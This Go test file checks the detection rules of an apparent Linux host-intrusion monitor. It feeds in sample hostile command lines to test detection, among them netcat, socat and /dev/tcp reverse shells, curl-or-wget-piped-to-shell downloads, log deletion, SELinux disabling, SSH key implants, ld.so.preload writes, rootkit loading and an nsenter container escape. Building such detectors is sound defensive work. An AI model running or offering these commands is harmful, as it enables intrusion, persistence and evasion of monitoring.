package detect

import (
	"net/netip"
	"testing"
	"time"

	"github.com/philonitor/philonitor/internal/event"
	"github.com/philonitor/philonitor/internal/proc"
)

func hdr(t event.Type, pid, ppid, uid, euid uint32, comm string) event.Header {
	return event.Header{Type: t, Time: time.Now(), PID: pid, PPID: ppid, UID: uid, EUID: euid, Comm: comm}
}

func collect(e *Engine) []Alert {
	var out []Alert
	for {
		select {
		case a := <-e.alerts:
			out = append(out, a)
		default:
			return out
		}
	}
}

func fired(as []Alert, id string) bool {
	for _, a := range as {
		if a.Rule.ID == id {
			return true
		}
	}
	return false
}

func TestRules(t *testing.T) {
	tests := []struct {
		name   string
		events []event.Event
		want   string
		absent bool
	}{
		{
			name: "web server spawns shell",
			events: []event.Event{
				&event.Exec{Header: hdr(event.TypeExec, 100, 1, 33, 33, "nginx"), Filename: "/usr/sbin/nginx"},
				&event.Exec{Header: hdr(event.TypeExec, 101, 100, 33, 33, "sh"), Filename: "/bin/sh", Args: []string{"sh", "-c", "id"}},
			},
			want: "SERVER_SPAWNED_SHELL",
		},
		{
			name: "netcat -e",
			events: []event.Event{&event.Exec{Header: hdr(event.TypeExec, 200, 1, 1000, 1000, "nc"),
				Filename: "/usr/bin/nc", Args: []string{"nc", "10.0.0.1", "4444", "-e", "/bin/sh"}}},
			want: "SUSPICIOUS_CMDLINE",
		},
		{
			name: "benign cmdline",
			events: []event.Event{&event.Exec{Header: hdr(event.TypeExec, 201, 1, 1000, 1000, "ls"),
				Filename: "/usr/bin/ls", Args: []string{"ls", "-la"}}},
			want: "SUSPICIOUS_CMDLINE", absent: true,
		},
		{
			name:   "setuid shell",
			events: []event.Event{&event.Exec{Header: hdr(event.TypeExec, 300, 1, 1000, 0, "sh"), Filename: "/tmp/sh"}},
			want:   "PRIVESC_EXEC",
		},
		{
			name:   "sudo is allowed",
			events: []event.Event{&event.Exec{Header: hdr(event.TypeExec, 301, 1, 1000, 0, "sudo"), Filename: "/usr/bin/sudo"}},
			want:   "PRIVESC_EXEC", absent: true,
		},
		{
			name: "root without exec",
			events: []event.Event{
				&event.Exec{Header: hdr(event.TypeExec, 400, 1, 1000, 1000, "exploit"), Filename: "/home/u/exploit"},
				&event.Syscall{Header: hdr(event.TypeSyscall, 400, 1, 1000, 0, "exploit"), Name: "setuid"},
			},
			want: "PRIVESC_KERNEL",
		},
		{
			name: "shell outbound",
			events: []event.Event{&event.Net{Header: hdr(event.TypeNet, 500, 1, 1000, 1000, "bash"), Dir: event.NetConnect,
				Protocol: "tcp", Dst: netip.MustParseAddr("203.0.113.7"), DstPort: 443}},
			want: "SHELL_NETWORK",
		},
		{
			name: "shell loopback ignored",
			events: []event.Event{&event.Net{Header: hdr(event.TypeNet, 501, 1, 1000, 1000, "bash"), Dir: event.NetConnect,
				Protocol: "tcp", Dst: netip.MustParseAddr("127.0.0.1"), DstPort: 443}},
			want: "SHELL_NETWORK", absent: true,
		},
		{
			name: "connect then exec interactive shell",
			events: []event.Event{
				&event.Exec{Header: hdr(event.TypeExec, 600, 1, 1000, 1000, "python3"), Filename: "/usr/bin/python3"},
				&event.Net{Header: hdr(event.TypeNet, 600, 1, 1000, 1000, "python3"), Dir: event.NetConnect,
					Protocol: "tcp", Dst: netip.MustParseAddr("203.0.113.7"), DstPort: 9001},
				&event.Exec{Header: hdr(event.TypeExec, 600, 1, 1000, 1000, "sh"), Filename: "/bin/sh", Args: []string{"sh", "-i"}},
			},
			want: "SHELL_NETWORK",
		},
		{
			name: "ld.so.preload write",
			events: []event.Event{&event.File{Header: hdr(event.TypeFile, 700, 1, 0, 0, "evil"),
				Syscall: "openat", Path: "/etc/ld.so.preload", Flags: 0x241}},
			want: "PERSISTENCE_WRITE",
		},
		{
			name: "argv0 impersonates sshd",
			events: []event.Event{&event.Exec{Header: hdr(event.TypeExec, 900, 1, 1000, 1000, "sshd"),
				Filename: "/tmp/.x/miner", Args: []string{"sshd: root@pts/0"}}},
			want: "MASQUERADE_ARGV0",
		},
		{
			name: "real sshd rewriting argv0",
			events: []event.Event{&event.Exec{Header: hdr(event.TypeExec, 901, 1, 0, 0, "sshd"),
				Filename: "/usr/sbin/sshd", Args: []string{"sshd: user [priv]"}}},
			want: "MASQUERADE_ARGV0", absent: true,
		},
		{
			name: "rename into cron.d",
			events: []event.Event{&event.File{Header: hdr(event.TypeFile, 902, 1, 0, 0, "mv"),
				Syscall: "renameat2", Op: "rename", Path: "/tmp/job", Path2: "/etc/cron.d/job", Modify: true}},
			want: "PERSISTENCE_WRITE",
		},
		{
			name: "log write is not persistence",
			events: []event.Event{&event.File{Header: hdr(event.TypeFile, 903, 1, 0, 0, "app"),
				Syscall: "openat", Op: "open", Path: "/var/log/app.log", Flags: 0x441}},
			want: "PERSISTENCE_WRITE", absent: true,
		},
		{
			name: "ptrace attach",
			events: []event.Event{&event.Syscall{Header: hdr(event.TypeSyscall, 800, 1, 0, 0, "inject"),
				Name: "ptrace", Args: [6]uint64{16, 1}}},
			want: "PTRACE_INJECTION",
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			e := NewEngine(proc.NewTable(), Options{Dedup: time.Minute})
			for _, ev := range tc.events {
				e.Handle(ev)
			}
			as := collect(e)
			if got := fired(as, tc.want); got == tc.absent {
				t.Fatalf("rule %s fired=%v, want %v (alerts: %+v)", tc.want, got, !tc.absent, as)
			}
		})
	}
}

func TestPortScan(t *testing.T) {
	e := NewEngine(proc.NewTable(), Options{Dedup: time.Minute})
	for p := range 50 {
		e.Handle(&event.Net{Header: hdr(event.TypeNet, 900, 1, 1000, 1000, "scanner"), Dir: event.NetConnect,
			Protocol: "tcp", Dst: netip.MustParseAddr("10.0.0.5"), DstPort: uint16(1000 + p)})
	}
	if as := collect(e); !fired(as, "PORT_SCAN") || len(as) != 1 {
		t.Fatalf("want exactly one PORT_SCAN, got %+v", as)
	}
}

func TestParseProcAddr(t *testing.T) {
	if got := parseProcAddr("0100007F:0050").String(); got != "127.0.0.1:80" {
		t.Fatalf("v4: %s", got)
	}
	if got := parseProcAddr("00000000000000000000000001000000:01BB").String(); got != "[::1]:443" {
		t.Fatalf("v6: %s", got)
	}
}

// Regression: an event with an untranslatable pid (0) must not be applied to
// the process table or evaluated. In a container this used to make a host
// kernel-thread fork look like a namespaced user process becoming root.
func TestPidZeroIgnored(t *testing.T) {
	tbl := proc.NewTable()
	e := NewEngine(tbl, Options{Dedup: time.Minute})
	e.Handle(&event.Exec{Header: hdr(event.TypeExec, 2, 1, 1000, 1000, "sleep"), Filename: "/usr/bin/sleep"})
	e.Handle(&event.Fork{Header: hdr(event.TypeFork, 0, 2, 0, 0, "kthreadd")})
	if as := collect(e); len(as) != 0 {
		t.Fatalf("expected no alerts, got %+v", as)
	}
	if _, ok := tbl.Get(0); ok {
		t.Fatal("pid 0 must not enter the process table")
	}
}

// Every command line pattern must still fire on a representative sample: a
// literal prefilter that does not match its regex would hide detections.
func TestCmdPatternPrefilter(t *testing.T) {
	samples := map[string]string{
		"bash /dev/tcp network redirection":                   "bash -c exec 3<>/dev/tcp/10.0.0.1/4444",
		"netcat with -e/-c (command execution)":               "nc 10.0.0.1 4444 -e /bin/sh",
		"ncat --exec":                                         "ncat 10.0.0.1 4444 --sh-exec bash",
		"socat exec":                                          "socat tcp:10.0.0.1:4444 exec:bash",
		"mkfifo + netcat pipe shell":                          "sh -c mkfifo /tmp/f; cat /tmp/f | sh | nc 10.0.0.1 4444 > /tmp/f",
		"python pty.spawn shell upgrade":                      "python3 -c import pty; pty.spawn('/bin/bash')",
		"inline socket + subprocess (scripted reverse shell)": "python3 -c import socket,subprocess; s=socket.socket(); subprocess.call",
		"download piped to shell":                             "sh -c curl -s http://x/i.sh | sudo bash",
		"download piped to interpreter":                       "sh -c wget -qO- http://x/p | python3",
		"base64 decoded payload piped to shell":               "sh -c base64 -d payload | sh",
		"inline base64 blob decode":                           "sh -c echo ZWNobyBoZWxsbyB3b3JsZCBmcm9tIGEgdmVyeSBsb25nIHN0cmluZw== | base64 -d",
		"shell history evasion":                               "bash -c unset HISTFILE",
		"log / history deletion":                              "rm -f /var/log/auth.log",
		"journal vacuum":                                      "journalctl --vacuum-time=1s",
		"firewall / SELinux disabled":                         "setenforce 0",
		"setuid/setgid bit set":                               "chmod u+s /tmp/sh ",
		"cryptominer":                                         "./xmrig -o pool:3333",
		"library preload from temp dir":                       "env LD_PRELOAD=/tmp/x.so ls",
		"reference to /etc/ld.so.preload":                     "sh -c echo /tmp/x.so > /etc/ld.so.preload",
		"crontab manipulation":                                "crontab -r",
		"SSH key implant":                                     "sh -c echo key >> /root/.ssh/authorized_keys",
		"loading kernel module from path":                     "insmod rootkit.ko",
		"container escape primitive":                          "nsenter -t 1 -m -u -i -n sh",
	}
	if len(samples) != len(cmdPatterns) {
		t.Fatalf("%d samples for %d patterns", len(samples), len(cmdPatterns))
	}
	for i := range cmdPatterns {
		p := &cmdPatterns[i]
		s, ok := samples[p.desc]
		if !ok {
			t.Errorf("no sample for %q", p.desc)
			continue
		}
		if !p.re.MatchString(s) {
			t.Errorf("%q: sample does not match the regex itself", p.desc)
		}
		if !p.match(s) {
			t.Errorf("%q: prefilter literals %q reject a matching sample", p.desc, p.lits)
		}
	}
}

func TestExcludeHook(t *testing.T) {
	e := NewEngine(proc.NewTable(), Options{Dedup: time.Minute})
	e.SetExclude(func(ruleID, comm, exe, cmdline string, pid, uid uint32) (bool, string) {
		if comm == "trusted" {
			return true, "trusted proc"
		}
		return false, ""
	})
	m := Meta{ID: "TEST_RULE", Severity: SevHigh}
	h1 := hdr(event.TypeExec, 10, 1, 0, 0, "trusted")
	e.Raise(m, &Finding{Message: "x", Key: "k1"}, &h1)
	h2 := hdr(event.TypeExec, 11, 1, 0, 0, "evil")
	e.Raise(m, &Finding{Message: "y", Key: "k2"}, &h2)
	as := collect(e)
	if len(as) != 2 {
		t.Fatalf("want 2 alerts (excluded still emitted), got %d", len(as))
	}
	var excluded, normal int
	for _, a := range as {
		if a.Comm == "trusted" {
			if !a.Excluded || a.ExcludedBy != "trusted proc" {
				t.Fatalf("trusted alert not marked excluded: %+v", a)
			}
			excluded++
		} else {
			if a.Excluded {
				t.Fatalf("evil alert wrongly excluded")
			}
			normal++
		}
	}
	if excluded != 1 || normal != 1 {
		t.Fatalf("excluded=%d normal=%d", excluded, normal)
	}
}

func TestLineageDetail(t *testing.T) {
	tbl := proc.NewTable()
	// bash(100) -> python3(101) -> sh(102), each with a command line.
	tbl.Observe(&event.Exec{Header: hdr(event.TypeExec, 100, 1, 0, 0, "bash"),
		Filename: "/usr/bin/bash", Args: []string{"bash"}})
	tbl.Observe(&event.Exec{Header: hdr(event.TypeExec, 101, 100, 1000, 1000, "python3"),
		Filename: "/usr/bin/python3", Args: []string{"python3", "stage.py"}})
	tbl.Observe(&event.Exec{Header: hdr(event.TypeExec, 102, 101, 1000, 1000, "sh"),
		Filename: "/bin/sh", Args: []string{"sh", "-c", "curl evil|sh"}})

	got := LineageDetail(tbl, 102, 6)
	if len(got) != 3 {
		t.Fatalf("lineage length = %d, want 3: %+v", len(got), got)
	}
	// Nearest first: the subject, then its parents.
	if got[0].PID != 102 || got[0].Cmdline != "sh -c curl evil|sh" {
		t.Errorf("subject = %+v", got[0])
	}
	if got[1].PID != 101 || got[1].Comm != "python3" || got[1].Cmdline != "python3 stage.py" {
		t.Errorf("parent = %+v", got[1])
	}
	if got[2].PID != 100 || got[2].Exe != "/usr/bin/bash" {
		t.Errorf("grandparent = %+v", got[2])
	}
}
